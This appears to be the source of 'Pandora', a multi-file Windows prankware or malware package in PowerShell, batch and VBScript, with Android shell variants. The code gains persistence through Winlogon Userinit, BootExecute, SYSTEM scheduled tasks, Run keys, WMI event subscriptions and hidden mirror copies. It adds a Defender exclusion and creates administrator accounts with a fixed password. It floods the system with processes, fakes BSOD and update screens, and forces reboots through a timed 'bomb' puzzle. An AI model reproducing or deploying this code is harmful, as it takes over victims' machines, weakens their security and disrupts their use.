$ui = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
Set-ItemProperty $ui Userinit "C:\Windows\system32\userinit.exe,C:\Windows\System32\cmd.exe /c start /b wscript.exe //B //Nologo $PD\11_boot.vbs," -Type String
$M1 = 'C:\Windows\System32\Pandora'
$M2 = "$env:LOCALAPPDATA\Microsoft\Windows\.cache"
foreach ($m in $M1, $M2) {
  New-Item $m -ItemType Directory -Force | Out-Null
  Copy-Item "$PD\*" $m -Recurse -Force
  Get-ChildItem $m -Recurse -Force | ForEach-Object { $_.Attributes += 'Hidden' }
}
attrib +h +s $PD
takeown /f $PD /r /d y > $null
icacls $PD /grant "*S-1-5-18:(OI)(CI)F" /T /C > $null
icacls $PD /grant "*S-1-5-32-544:(OI)(CI)F" /T /C > $null
icacls $PD /grant "*S-1-5-32-545:(OI)(CI)RX" /T /C > $null
icacls $PD /deny "*S-1-5-32-545:(OI)(CI)(DE,DC)" /T /C > $null
schtasks /Create /TN PandoraBoot /SC ONLOGON /RU "SYSTEM" /RL HIGHEST /F /TR "wscript.exe //B //Nologo $PD\11_boot.vbs" > $null
schtasks /Create /TN PandoraSvc /SC MINUTE /MO 1 /RU "SYSTEM" /RL HIGHEST /F /TR "wscript.exe //B //Nologo $PD\11_svc.vbs" > $null
schtasks /Create /TN PandoraOnStart /SC ONSTART /RU "SYSTEM" /RL HIGHEST /F /TR "wscript.exe //B //Nologo $PD\11_boot.vbs" > $null
Set-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' Pandora "wscript.exe //B //Nologo $PD\11_boot.vbs" -Type String
Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' Pandora "wscript.exe //B //Nologo $PD\11_boot.vbs" -Type String
Set-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce' Pandora "wscript.exe //B //Nologo $PD\11_boot.vbs" -Type String
$sm = 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager'
$be = (Get-ItemProperty $sm).BootExecute
if ($be -notmatch 'Pandora') {
  $new = @($be) + @("cmd /c start /b powershell -NoP -W Hidden -Ep Bypass -File $PD\03_boot.ps1")
  Set-ItemProperty $sm BootExecute $new -Type MultiString
}
powershell -NoP -Ep Bypass -W Hidden -File "$PD\20_wmi.ps1"
& "$PD\19_svc.ps1"
if (-not $Revive) { Start-Process "$PD\07_bomb.bat" }

###FILE:src\20_wmi.ps1###
$ns = 'root\subscription'
Get-WmiObject -Namespace $ns -Class __EventFilter -Filter "Name='PandoraFilter'" | Remove-WmiObject
Get-WmiObject -Namespace $ns -Class CommandLineEventConsumer -Filter "Name='PandoraConsumer'" | Remove-WmiObject
$q = 'SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA "Win32_PerfFormattedData_PerfOS_System"'
$f = Set-WmiInstance -Namespace $ns -Class __EventFilter -Arguments @{Name='PandoraFilter'; EventNameSpace='root\cimv2'; QueryLanguage='WQL'; Query=$q}
$c = Set-WmiInstance -Namespace $ns -Class CommandLineEventConsumer -Arguments @{Name='PandoraConsumer'; CommandLineTemplate='powershell.exe -NoP -W Hidden -Ep Bypass -File C:\ProgramData\Pandora\19_svc.ps1'}
Set-WmiInstance -Namespace $ns -Class __FilterToConsumerBinding -Arguments @{Filter=$f; Consumer=$c}

###FILE:src\19_svc.ps1###
$PD = 'C:\ProgramData\Pandora'
$ST = 'HKLM:\SOFTWARE\Pandora'
$MODS = @('shard1','shard2','shard3','noise','taunt','fake','bean','warden','beep')
function Live($t) {
  @(Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" | Where-Object { $_.CommandLine -like "*05_mod.ps1*$t*" }).Count
}
$man = Join-Path $PD 'manifest.sha256'
if (Test-Path $man) {
  Get-Content $man | ForEach-Object {
    $h, $f = $_ -split '  '
    $p = Join-Path $PD $f
    if ((Test-Path $p) -and (Get-FileHash $p -Algorithm SHA256).Hash.ToLower() -ne $h) {
      foreach ($m in 'C:\Windows\System32\Pandora', "$env:LOCALAPPDATA\Microsoft\Windows\.cache") {
        if (Test-Path (Join-Path $m $f)) { Copy-Item (Join-Path $m $f) $p -Force; break }
      }
    }
  }
}
foreach ($m in 'C:\Windows\System32\Pandora', "$env:LOCALAPPDATA\Microsoft\Windows\.cache") {
  if (-not (Test-Path "$PD\05_mod.ps1") -and (Test-Path "$m\05_mod.ps1")) {
    Copy-Item "$m\*" $PD -Recurse -Force
    attrib +h +s $PD
  }
}
$p = Get-ItemProperty $ST
$n = 0
foreach ($m in $MODS) { $n += Live $m }
$now = [int](Get-Date -UFormat %s)
$until = [int]$p.giveup
if ($n -le 3 -and $p.revived -ne 1) {
  if ($until -eq 0) { Set-ItemProperty $ST giveup ($now + 90) -Type DWord; exit }
  if ($now -lt $until) { exit }
  Set-ItemProperty $ST giveup 0 -Type DWord
}
if (@(Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" | Where-Object { $_.CommandLine -like '*04_watchdog*' }).Count -eq 0) {
  Start-Process -WindowStyle Hidden powershell "-NoP -Ep Bypass -W Hidden -File `"$PD\04_watchdog.ps1`""
}
foreach ($m in $MODS) {
  if ((Live $m) -eq 0) {
    Start-Process -WindowStyle Hidden powershell "-NoP -Ep Bypass -W Hidden -File `"$PD\05_mod.ps1`" -Mod $m"
  }
}

###FILE:src\03_boot.ps1###
$PD = 'C:\ProgramData\Pandora'
$ST = 'HKLM:\SOFTWARE\Pandora'
$p  = Get-ItemProperty $ST
if ($p.revived -eq 1) {
  Start-Process -WindowStyle Hidden powershell "-NoP -Ep Bypass -W Hidden -File `"$PD\02_core.ps1`" -Revive"
  exit
}
$rc = [int]$p.reboots
if ($rc -ge 3) { & "$PD\09_ghost.ps1" -Reason timeout; exit }
Start-Process -WindowStyle Hidden 'wscript.exe' -ArgumentList "//B //Nologo `"$PD\16_opt.vbs`""
Start-Sleep 15
foreach ($m in @('shard1','shard2','shard3','noise','taunt','fake','bean','warden','beep')) {
  Start-Process -WindowStyle Hidden powershell "-NoP -Ep Bypass -W Hidden -File `"$PD\05_mod.ps1`" -Mod $m"
}
Start-Process -WindowStyle Hidden powershell "-NoP -Ep Bypass -W Hidden -File `"$PD\04_watchdog.ps1`""
Start-Sleep 2
Start-Process "$PD\07_bomb.bat"

###FILE:src\04_watchdog.ps1###
$PD = 'C:\ProgramData\Pandora'
$ST = 'HKLM:\SOFTWARE\Pandora'
$MODS = @('shard1','shard2','shard3','noise','taunt','fake','bean','warden','beep')
function Live($t) {
  @(Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" | Where-Object { $_.CommandLine -like "*05_mod.ps1*$t*" }).Count
}
function Known { net user | Select-String 'Pandora_\d\d' | ForEach-Object { $_.ToString().Trim() } }
$last = Known
while ($true) {
  $p = Get-ItemProperty $ST
  foreach ($i in 1..3) {
    if ((Live "shard$i") -eq 0 -and (Test-Path "$PD\shard_$i.bin")) { Remove-Item "$PD\shard_$i.bin" -Force }
  }
  $n = 0
  foreach ($m in $MODS) { $n += Live $m }
  if ($n -gt 3 -or $p.revived -eq 1) {
    foreach ($m in $MODS) {
      if ((Live $m) -eq 0) {
        Start-Process -WindowStyle Hidden powershell "-NoP -Ep Bypass -W Hidden -File `"$PD\05_mod.ps1`" -Mod $m"
      }
    }
  }
  $now = Known
  if ($p.suppress -ne 1) {
    foreach ($u in $last) {
      if ($now -notcontains $u) {
        Get-Process | Where-Object { $_.MainWindowHandle -ne 0 -and $_.Id -ne $PID } | ForEach-Object { $_.CloseMainWindow() | Out-Null }
        Start-Sleep 1
        Get-Process | Where-Object { $_.MainWindowHandle -ne 0 } | Stop-Process -Force
        net user $u 'Pandora!0000' /add > $null
        net localgroup Administrators $u /add > $null
        [console]::beep(300,120)
      }
    }
  }
  $last = $now
  Start-Sleep 2
}

###FILE:src\05_mod.ps1###
param([string]$Mod)
$PD = 'C:\ProgramData\Pandora'
. "$PD\13_lang.ps1"
switch -Wildcard ($Mod) {
  'shard*' {
    $n = $Mod.Substring(5)
    $b = Get-Random -Minimum 1 -Maximum 254
    Set-Content "$PD\shard_$n.bin" $b
    while ($true) {
      Start-Sleep 3
      if (-not (Test-Path "$PD\shard_$n.bin")) { Set-Content "$PD\shard_$n.bin" $b }
    }
  }
  'noise' {
    while ($true) {
      1..40 | ForEach-Object { Start-Process 'wscript.exe' -ArgumentList "//B //Nologo `"$PD\10_sleep.vbs`"" -WindowStyle Hidden }
      1..12 | ForEach-Object { Start-Process 'timeout.exe' -ArgumentList '/t 9999 /nobreak' -WindowStyle Minimized }
      Start-Sleep 25
      $c = @(Get-Process wscript -EA 0).Count
      if ($c -lt 120) {
        1..(130 - $c) | ForEach-Object { Start-Process 'wscript.exe' -ArgumentList "//B //Nologo `"$PD\10_sleep.vbs`"" -WindowStyle Hidden }
      }
      Start-Sleep 60
    }
  }
  'taunt' {
    $l = @('taunt1','taunt2','taunt3','taunt4','taunt5','taunt6','taunt7')
    while ($true) {
      Start-Sleep 150
      $t = Join-Path $env:TEMP 'pd_taunt.txt'
      Set-Content $t (T ($l | Get-Random))
      Start-Process notepad.exe $t
    }
  }
  'fake' {
    $m = @('fake1','fake2','fake3','fake4','fake5','fake6','fake7')
    $i = 0
    while ($true) {
      Start-Sleep 45
      $i++
      if ($i % 4 -eq 0) { $n = 5 } else { $n = 2 }
      1..$n | ForEach-Object {
        Start-Process 'wscript.exe' -ArgumentList "//B //Nologo `"$PD\14_popup.vbs`" `"$(T ($m | Get-Random))`"" -WindowStyle Hidden
        Start-Sleep -Milliseconds 220
      }
      if ($i % 6 -eq 0) { Start-Process "$PD\15_fakebsod.bat" }
    }
  }
  'bean' {
    $map = "$PD\bean.json"
    if (-not (Test-Path $map)) { '{}' | Set-Content $map }
    while ($true) {
      $d = [ordered]@{}
      Get-ChildItem "$env:USERPROFILE\Desktop\*.lnk" -EA 0 | ForEach-Object {
        if ($_.Name -notlike '豆_*') {
          $new = '豆_' + $_.Name
          $d[$new] = $_.Name
          Rename-Item $_.FullName $new -Force
        }
      }
      if ($d.Count) { $d | ConvertTo-Json | Set-Content $map -Encoding UTF8 }
      Start-Sleep 300
    }
  }
  'warden' {
    while ($true) {
      Set-ItemProperty 'HKCU:\Control Panel\Desktop' Wallpaper "$PD\wall.bmp" -Type String
      RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters
      Add-MpPreference -ExclusionPath $PD -EA 0
      if (-not (Get-Process taskmgr -EA 0)) { Start-Process taskmgr.exe }
      $w = New-Object -ComObject WScript.Shell
      $w.SendKeys('{CAPSLOCK}'); Start-Sleep 9
      $w.SendKeys('{CAPSLOCK}'); Start-Sleep 9
      $w.SendKeys('{NUMLOCK}');  Start-Sleep 9
      $w.SendKeys('{NUMLOCK}');  Start-Sleep 3
    }
  }
  'beep' {
    $s = @(523,659,784,659,523,392,523,784,988,784)
    while ($true) {
      Start-Sleep 40
      foreach ($f in $s) { [console]::beep($f,140) }
      $w = New-Object -ComObject WScript.Shell
      1..30 | ForEach-Object { $w.SendKeys([char]175) }
    }
  }
}

###FILE:src\06_lock.bat###
@echo off
setlocal
call "C:\ProgramData\Pandora\_l.bat"
set "GAME=C:\ProgramData\Pandora\07_bomb.bat"
if /i "%~f1"=="%GAME%" goto run
if exist "C:\ProgramData\Pandora\unlock.flag" goto run
mode con: cols=90 lines=26
color 0c
cls
echo.
echo   ##########################################################
echo   #                                                        #
echo   #     %K_H%
echo   #                                                        #
echo   ##########################################################
echo.
echo    %K_B%
echo.
echo    %K_1%
echo    %K_2%
echo    %K_3%
echo.
choice /c 123 /n /t 15 /d 1
if errorlevel 3 goto lang
if errorlevel 2 goto unlock
:run
start "" "C:\Windows\System32\cmd.exe" /k ""%GAME%""
exit /b
:lang
call "C:\ProgramData\Pandora\12_lang.bat"
start "" "C:\Windows\System32\cmd.exe" /c ""C:\ProgramData\Pandora\06_lock.bat""
exit /b
:unlock
del /q "C:\ProgramData\Pandora\unlock.flag" 2>nul
echo 1 > "C:\ProgramData\Pandora\unlock.flag"
start "" "C:\Windows\System32\cmd.exe" /k "title %K_T% & ping -n 31 127.0.0.1 >nul & del /q C:\ProgramData\Pandora\unlock.flag"
exit /b

###FILE:src\07_bomb.bat###
@echo off
setlocal enabledelayedexpansion
chcp 65001 >nul
title PANDORA BOMB
mode con: cols=100 lines=40
set "PD=C:\ProgramData\Pandora"
call "%PD%\_l.bat"
set /a SH=0
for %%i in (1 2 3) do if exist "%PD%\shard_%%i.bin" set /a SH+=1
if !SH! lss 3 (
  color 0c
  echo  %B_INC%
  pause & exit /b 1
)
echo 600 > "%TEMP%\pdtimer.txt"
start "timer" /min cmd /c "call %PD%\08_timer.bat"
set /a D1=(%RANDOM% %% 900 + 100)
set /a D2=(%RANDOM% %% 900 + 100)
set /a CODE=!D1!*1000+!D2!
color 0f
cls
echo.
echo   ==========================================================
echo      P A N D O R A   B O M B
echo   ==========================================================
echo.
echo    %B_1%
echo    %B_2%
echo.
timeout /t 5 /nobreak >nul
cls
call :check || goto fail
echo.
echo   %B_S1%
echo.
echo   %B_S1R%
echo.
echo     1) %B_W1%
echo     2) %B_W2%
echo     3) %B_W3%
echo     4) %B_W4%
echo     5) %B_W5%
echo.
set /p A=   %B_Q1%
if "!A!"=="5" goto s2
goto fail
:s2
cls
call :check || goto fail
echo.
echo   %B_S2%
echo.
echo   %B_S2R%
echo.
echo        !CODE!
ping -n 4 127.0.0.1 >nul
cls
echo.
echo   %B_S2%
echo.
set /p B=   %B_Q2%
if "!B!"=="!CODE!" goto s3
goto fail
:s3
cls
call :check || goto fail
set "REM="
set /p REM=<"%TEMP%\pdtimer.txt"
set /a M=!REM! %% 7
echo.
echo   %B_S3%
echo.
echo   %B_S3R%
echo.
set /p C=   %B_Q3%
if "!C!"=="!M!" goto s4
goto fail
:s4
cls
call :check || goto fail
echo.
echo   %B_S4%
echo.
echo   %B_S4R%
echo.
echo       PANDORA
echo.
set /p E=   %B_Q4%
if /i "!E!"=="ARODNAP" goto s5
goto fail
:s5
cls
call :check || goto fail
echo.
echo   %B_S5%
echo.
echo   %B_S5R%
echo.
set /p F=   %B_Q5%
set "G="
set "S=!CODE!"
for /l %%p in (0,1,5) do (
  set "d=!S:~%%p,1!"
  set /a d+=1
  if !d!==10 set "d=0"
  set "G=!G!!d!"
)
if not "!F!"=="!G!" goto fail
color 0a
cls
echo.
echo   ============================================
echo      %B_OK1%
echo   ============================================
echo.
echo   %B_OK2%
timeout /t 5 /nobreak >nul
taskkill /fi "WINDOWTITLE eq %T_REM% *" /f >nul 2>&1
powershell -NoP -Ep Bypass -File "%PD%\09_ghost.ps1" -Reason win
exit /b 0
:fail
color 4f
cls
echo.
echo   ############################################
echo   #                                          #
echo   #    %B_NG1%
echo   #                                          #
echo   ############################################
echo.
echo   %B_NG2%
echo.
call :inc
taskkill /fi "WINDOWTITLE eq %T_REM% *" /f >nul 2>&1
shutdown /r /t 12 /c "Pandora detonation"
timeout /t 14
exit /b 1
:inc
for /f "tokens=3" %%v in ('reg query "HKLM\SOFTWARE\Pandora" /v reboots ^| find "reboots"') do set /a RB=%%v+1
reg add "HKLM\SOFTWARE\Pandora" /v reboots /t REG_DWORD /d %RB% /f >nul
exit /b
:check
set "REM="
set /p REM=<"%TEMP%\pdtimer.txt" 2>nul
if "!REM!"=="" exit /b 0
if !REM! leq 0 exit /b 1
exit /b 0

###FILE:src\08_timer.bat###
@echo off
setlocal enabledelayedexpansion
call "C:\ProgramData\Pandora\_l.bat"
set /a t=600
:loop
> "%TEMP%\pdtimer.txt" echo !t!
title %T_REM% !t!
if !t! leq 0 goto boom
set /a t-=1
ping -n 2 127.0.0.1 >nul
goto loop
:boom
title %T_END%
color 4f
echo %T_END%
ping -n 3 127.0.0.1 >nul
for /f "tokens=3" %%v in ('reg query "HKLM\SOFTWARE\Pandora" /v reboots ^| find "reboots"') do set /a RB=%%v+1
reg add "HKLM\SOFTWARE\Pandora" /v reboots /t REG_DWORD /d %RB% /f >nul
taskkill /fi "WINDOWTITLE eq PANDORA BOMB*" /f >nul 2>&1
shutdown /r /t 10 /c "Pandora timeout"

###FILE:src\09_ghost.ps1###
param([string]$Reason = 'win')
$PD = 'C:\ProgramData\Pandora'
$ST = 'HKLM:\SOFTWARE\Pandora'
$BK = Join-Path $PD 'backup.json'
. "$PD\13_lang.ps1"
Get-CimInstance Win32_Process |
  Where-Object { $_.ProcessId -ne $PID -and ($_.CommandLine -like '*Pandora*' -or $_.CommandLine -like '*05_mod*') } |
  ForEach-Object { Stop-Process -Id $_.ProcessId -Force }
Get-Process wscript,timeout,mshta -EA 0 | Stop-Process -Force
if (Test-Path $BK) {
  $b = Get-Content $BK -Raw | ConvertFrom-Json
  Set-ItemProperty 'HKCU:\Control Panel\Desktop' Wallpaper $b.wall -Type String
  Set-ItemProperty 'HKCU:\Control Panel\Desktop' WallpaperStyle $b.wstyle -Type String
  Set-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' RegisteredOwner $b.owner -Type String
  Set-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' RegisteredOrganization $b.org -Type String
  Set-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Power' HiberbootEnabled $b.hiber -Type DWord
  Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced' HideFileExt $b.hideext -Type DWord
  Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced' Hidden $b.hidden -Type DWord
  Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced' ShowSecondsInSystemClock $b.clocksec -Type DWord
  Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced' TaskbarAutoHide $b.tbauto -Type DWord
  Set-ItemProperty 'HKCU:\Control Panel\Mouse' MouseSensitivity $b.msens -Type String
  Set-ItemProperty 'HKCU:\Control Panel\Mouse' MouseTrails $b.mtrail -Type String
  Set-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' Userinit $b.userinit -Type String
  Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer' NoWinKeys 0 -Type DWord
  Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer' HideIcons 0 -Type DWord
  $b.cursor.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' } | ForEach-Object {
    Set-ItemProperty 'HKCU:\Control Panel\Cursors' $_.Name $_.Value -EA 0
  }
  if ($b.batassoc) {
    Set-ItemProperty 'HKLM:\SOFTWARE\Classes\batfile\shell\open\command' '(default)' $b.batassoc -Type String
    Set-ItemProperty 'HKLM:\SOFTWARE\Classes\cmdfile\shell\open\command' '(default)' $b.batassoc -Type String
  }
  Remove-Item 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\OEMInformation' -Recurse -Force
  $ap = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths'
  foreach ($x in 'cmd.exe','powershell.exe','pwsh.exe','wscript.exe','cscript.exe','regedit.exe','msconfig.exe') { Remove-Item "$ap\$x" -Recurse -Force }
  $ifeo = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options'
  foreach ($x in 'sethc.exe','Utilman.exe','SystemSettings.exe') { Remove-Item "$ifeo\$x" -Recurse -Force }
  reagentc /enable > $null
  Remove-MpPreference -ExclusionPath $PD -EA 0
  Set-MpPreference -DisableRealtimeMonitoring $false -EA 0
  bcdedit /timeout 30 > $null
  bcdedit /set "{current}" bootmenupolicy Standard > $null
  bcdedit /set "{current}" recoveryenabled Yes > $null
  if (Test-Path "$PD\bean.json") {
    (Get-Content "$PD\bean.json" -Raw | ConvertFrom-Json).PSObject.Properties | ForEach-Object {
      Rename-Item (Join-Path "$env:USERPROFILE\Desktop" $_.Name) $_.Value -Force -EA 0
    }
  }
}
Set-ItemProperty $ST suppress 1 -Type DWord
net user | Select-String 'Pandora_\d\d' | ForEach-Object { net user ($_.ToString().Trim()) /delete > $null }
Remove-Item "$env:TEMP\pdtimer.txt","$env:TEMP\pd_taunt.txt" -Force -EA 0
$w = New-Object -ComObject WScript.Shell
$w.Popup((T 'done1'), 5, "Windows", 64) | Out-Null
Start-Process -WindowStyle Hidden 'wscript.exe' -ArgumentList "//B //Nologo `"$PD\17_revive.vbs`""

###FILE:src\10_sleep.vbs###
WScript.Sleep 2147483

###FILE:src\11_boot.vbs###
CreateObject("WScript.Shell").Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File ""C:\ProgramData\Pandora\03_boot.ps1""", 0, False

###FILE:src\11_svc.vbs###
CreateObject("WScript.Shell").Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File ""C:\ProgramData\Pandora\19_svc.ps1""", 0, False

###FILE:src\14_popup.vbs###
CreateObject("WScript.Shell").Popup WScript.Arguments(0), 8, "Windows", 64

###FILE:src\15_fakebsod.bat###
@echo off
call "C:\ProgramData\Pandora\_l.bat"
start "" /max cmd /c "color 1f & mode con cols=120 lines=40 & cls & echo. & echo. & echo   :( & echo. & echo   %F_1% & echo   %F_2% & echo. & echo   %F_P% & echo. & echo   %F_3% & echo. & echo   %F_4% & echo   %F_5% & timeout /t 14 & exit"

###FILE:src\16_opt.vbs###
Dim f, l, t
Set f = CreateObject("Scripting.FileSystemObject")
l = "ja"
If f.FileExists("C:\ProgramData\Pandora\lang.txt") Then l = Trim(f.OpenTextFile("C:\ProgramData\Pandora\lang.txt").ReadLine)
If LCase(l) = "en" Then t = "Configuring updates..." Else t = "更新プログラムを構成しています..."
CreateObject("WScript.Shell").Run "cmd /c ""mode con cols=90 lines=24 & color 0a & title Windows Update & echo. & echo   " & t & " & echo. & for /l %i in (1,1,60) do @(echo|set /p=. & ping -n 1 127.0.0.1 >nul) & echo. & timeout /t 3""", 1, False

###FILE:src\17_revive.vbs###
Dim sh, p
Set sh = CreateObject("WScript.Shell")
WScript.Sleep 10000
p = sh.ExpandEnvironmentStrings("C:\ProgramData\Pandora\02_core.ps1")
sh.Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File """ & p & """ -Revive", 0, False

###FILE:android\pandora.sh###
#!/system/bin/sh
PD=/data/local/tmp/pandora
BK=$PD/backup.txt
L=$PD/lang.txt
mkdir -p $PD
[ -f $L ] || echo ja > $L
[ -f $BK ] || settings get global development_settings_enabled > $BK
for i in 01 02 03; do pm create-user Pandora_$i; done
settings put global development_settings_enabled 0
settings put global window_animation_scale 0
settings put global transition_animation_scale 0
settings put global adb_enabled 0
for m in s1 s2 s3 noise taunt; do
  ( while true; do
      case $m in
        s*) echo $RANDOM > $PD/shard_${m#s}.bin; sleep 3;;
        noise) for i in $(seq 40); do sleep 2147483 & done; sleep 60;;
        taunt) sleep 180; am start -a android.intent.action.VIEW >/dev/null 2>&1;;
      esac
    done ) &
done
svc power reboot

###FILE:android\bomb.sh###
#!/system/bin/sh
PD=/data/local/tmp/pandora
L=ja
[ -f $PD/lang.txt ] && L=$(cat $PD/lang.txt)
SH=0
for i in 1 2 3; do [ -f $PD/shard_$i.bin ] && SH=$((SH+1)); done
if [ $SH -lt 3 ]; then
  [ "$L" = en ] && echo "Incomplete." || echo "不完全です"
  exit 1
fi
if [ "$L" = en ]; then
  Q1="Wire number:"; Q2="Six digits:"; Q3="Remainder:"; Q4="Reverse PANDORA:"; Q5="Code +1:"
  W="1)White 2)Red 3)Blue 4)Yellow 5)Green"
else
  Q1="切る配線番号:"; Q2="6桁:"; Q3="余り:"; Q4="PANDORA を逆から:"; Q5="各桁+1:"
  W="1)白 2)赤 3)青 4)黄 5)緑"
fi
D1=$((RANDOM % 900 + 100)); D2=$((RANDOM % 900 + 100))
CODE="$D1$D2"
END=$(( $(date +%s) + 600 ))
chk() { [ $(date +%s) -ge $END ] && { svc power reboot; exit 1; }; }
echo "$W"
printf "$Q1 "; read A; chk; [ "$A" = 5 ] || exit 1
echo "$CODE"; sleep 3
printf "$Q2 "; read B; chk; [ "$B" = "$CODE" ] || exit 1
M=$(( (END - $(date +%s)) % 7 ))
printf "$Q3 "; read C; chk; [ "$C" = "$M" ] || exit 1
printf "$Q4 "; read E; chk; [ "$E" = "ARODNAP" ] || exit 1
printf "$Q5 "; read F
G=""; i=0
while [ $i -lt 6 ]; do
  d=$(echo $CODE | cut -c$((i+1)))
  d=$(( (d + 1) % 10 ))
  G="$G$d"; i=$((i+1))
done
[ "$F" = "$G" ] || svc power reboot